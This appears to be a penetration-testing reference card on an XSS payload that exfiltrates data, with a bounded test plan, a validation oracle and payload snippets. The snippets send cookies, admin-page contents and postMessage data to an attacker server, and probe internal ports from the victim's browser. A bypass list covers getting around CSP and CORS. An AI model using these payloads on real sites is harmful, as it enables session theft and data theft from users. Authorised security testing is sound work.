# XSS Information Exfiltration Payload (multi-transport JS)

`pentesting-web/xss-cross-site-scripting/xss-information-exfiltration-payload.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xss-cross-site-scripting/xss-information-exfiltration-payload.md)

> A single configurable JavaScript XSS payload that harvests cookies, URL, page HTML, authenticated page content, internal-port probe results and postMessage data, then exfiltrates over image/XHR/fetch/sendBeacon/navigation channels.

## Fire when you see (fingerprints)
- Confirmed JS execution context (reflected/stored/DOM XSS) where arbitrary script runs
- No or weak CSP permitting new Image()/fetch()/XHR/sendBeacon to an attacker origin
- Same-origin endpoints worth reading (/admin, /flag) reachable with victim cookies
- postMessage listeners present on target page


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm a real JS-execution primitive already exists on an IG origin (reflected/stored/DOM XSS) — e.g. the `v-markdown` support-thread sink once landed (see xss-in-markdown card), or any confirmed `alert()` · *expect:* benign marker fires in V's context · *→* pass: P1 · fail: no XSS → this card is an overlay only, N/A until a primitive is confirmed, stop.
- [P0.2] set ATTACKER_SERVER = owned Burp Collaborator / webhook; owned V (victim) session; proxy on. Deploy a benign marker FIRST (card Detection), never the full exfil logic blind.

**P1 · Surface mapping**
- [P1.1] same-origin sensitive reads worth pulling in V's session: `/en/myaccount`-class pages, order history, `/uag/?process=` JSON holding email/address — map card's `/`,`/admin`,`/flag` to IG's real authed paths.
- [P1.2] CSP posture: presence/strength of `default-src`/`connect-src`/`img-src` — dictates which transport survives.
- [P1.3] postMessage listeners on IG pages (payment iframes paypal/revolut/pagbrasil; `igPopin` Vue) → `window.onmessage` sniff candidates.
- [P1.4] internal-port reachability from V's browser (`127.0.0.1`) — bounded probe surface only.

**P2 · Detection probes**
- [P2.1] *do:* one benign `new Image().src=COLLAB` from the XSS context · *expect:* Collaborator DNS/HTTP hit = channel open (no/weak CSP, card fingerprint) · *→* pass: P3 · fail: CSP blocks → P2.2.
- [P2.2] *do:* fire each remaining transport one at a time — `fetch(..,{mode:'no-cors'})`, `navigator.sendBeacon`, location-nav (card Bypasses/Payloads) · *expect:* ≥1 callback lands · *→* pass: P3 · fail: all channels blocked → blocked-by-control, stop.

**P3 · Confirmation**
- [P3.1] *do:* send one planted non-secret nonce (e.g. `document.title` or a sentinel you set, NOT cookies/PII) through the working channel · *expect:* exact nonce arrives at your Collaborator = end-to-end exfil confirmed · *→* pass: P4.

**P4 · Exploitation ladder** *(offensive template — keep to benign markers per card Notes; each rung stops at proof)*
- [P4.1] *do:* prove `document.cookie` is readable in-context — log the session-cookie NAME/length only · *expect:* session cookie present = cookie-theft capability demonstrated · floor: never exfil the value.
- [P4.2] *do:* `exfil_page_content` against ONE owned-account path, send a base64 LENGTH or a non-PII sentinel · *expect:* authenticated same-origin read capability demonstrated · floor: one record, redact, stop.

**P5 · Escalation & chaining**
- [P5.1] same-origin read → admin-only page/secret in V's session (card Escalation) only if V legitimately holds that access; demonstrate reachability, do not harvest.
- [P5.2] internal-port probe → SSRF-like internal-reachability knowledge (Related: internal port scanning). FLOOR: controlled target, low volume, a couple ports, STOP at first-reachable/trend — never the top-1000 blast, never third-party internal ranges.
- [P5.3] postMessage sniff → capture one benign `e.data` from an owned-flow iframe (Related: postMessage/SOME).

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: the underlying-XSS PoC that grants execution + benign-marker Collaborator callback + one redacted capability proof + raw req/resp + screenshot/HAR.
- [P6.2] run the 8-gate; severity = ceiling of the underlying XSS plus what was *demonstrably* reachable — do not inflate to "full ATO" without the chain proven.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control + evidence ref to this card and to the parent XSS finding; log which transports IG's CSP allowed vs blocked (blocked-by-control is first-class and reusable).


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** this is an exfil OVERLAY — gated on a confirmed parent XSS (a benign marker already executes in V's context, per the XSS / xss-in-markdown card). The transport is confirmed when a UNIQUE planted non-secret token (a sentinel the operator set, or `document.title`) sent from the XSS context arrives byte-exact at the operator's OAST/Collaborator — an OOB callback carrying attacker-chosen data. The signal is "the channel carried a known value off-origin," not "the script ran" (that is the parent card).
- **Success shapes:** per transport, any one confirms — `new Image().src`; `XMLHttpRequest` GET; `XMLHttpRequest` POST (the page default `EXFIL_BY_RQ_POST`); `fetch(...,{mode:'no-cors'})` GET/POST; `navigator.sendBeacon`; single-navigation `location`-batch (fires when request channels are CSP-blocked); plus the collectors they carry — same-origin authed read via `exfil_page_content(path)` in V's session, `window.onmessage` postMessage sniff, internal-port reachability via `fetch(127.0.0.1:port,{mode:'no-cors'})`. A channel blocked by CSP is `blocked-by-control`, not a negative for the others.
- **Benign proof (floor):** a planted non-secret nonce only — never cookies/PII; cookie-read capability shown by NAME/length, never the value; one owned-account authed-path read returned as a base64 LENGTH / non-PII sentinel (one record, redact); internal-port probe bounded to a couple of ports, stop at first-reachable — never the top-1000 blast, never third-party ranges; stop each rung at proof.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: the ceiling of the underlying XSS plus what was DEMONSTRABLY reached — same-origin authed read in a victim's context = High; a privileged/admin same-origin read or a landed session action = Critical; channel-open with only a benign nonce = the parent XSS's band. Never inflate to "full ATO" without the chain proven.
- **Fallback:** clean deterministic oracle (unique planted token arrives at the collector over the channel under test).

**Dedup:** per-input · key = the parent XSS sink this rides on (host + route-template + the exfil channel demonstrated) — it is the impact proof of that XSS finding, not a separate finding (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Confirm script execution with a benign marker before deploying full exfil logic
- Point ATTACKER_SERVER at a Burp Collaborator / listener and observe callbacks per info type


## Exploitation
- Collect document.cookie, document.URL, document.documentElement.innerHTML
- Same-origin GET read of sensitive paths via XHR (exfil_page_content on /, /admin, /flag, /flag.txt) then base64-encode and exfil
- Internal port scan from victim browser: fetch('http://127.0.0.1:PORT/', {mode:'no-cors'}) over a top-1000 port list, report reachable ports
- Sniff postMessage via window.onmessage handler and exfil e.data
- Per-info base64(encodeURI(btoa(text))) encoding so data survives GET/POST transport


## Escalation
- Chain same-origin content read to pull admin-only pages/secrets in victim's authenticated session
- Use internal-port probe results to pivot toward SSRF-like internal reachability knowledge


## Bypasses
- mode:'no-cors' fetch and new Image() avoid CORS restrictions for fire-and-forget exfil
- Multiple transports (img/XHR/fetch/beacon/navigation) to dodge environments that block one channel
- Location-based exfil batches all collected info into a single navigation when request channels are blocked


## Payloads
```
exfil_info('cookies', encode(document.cookie))
exfil_page_content('/admin')
fetch('http://127.0.0.1:'+port+'/',{mode:'no-cors'})
window.onmessage = e => exfil_info('onmessage', encode(e.data))
navigator.sendBeacon(ATTACKER_SERVER+'/exfil_by_nav/'+info_name, text)
```


## Tools
- Burp Collaborator / burpcollaborator.net
- Any HTTP listener / webhook endpoint


## Notes
- EXFIL_* boolean switches select one or more transports; GET methods recommended to exfil one info item at a time
- Default config in page uses EXFIL_BY_RQ_POST=true
- For bug bounty use: keep to benign markers; this page's full payload is an offensive template, not a report PoC


## Related
- XSS (reflected/stored/DOM)
- postMessage/SOME
- internal port scanning via browser
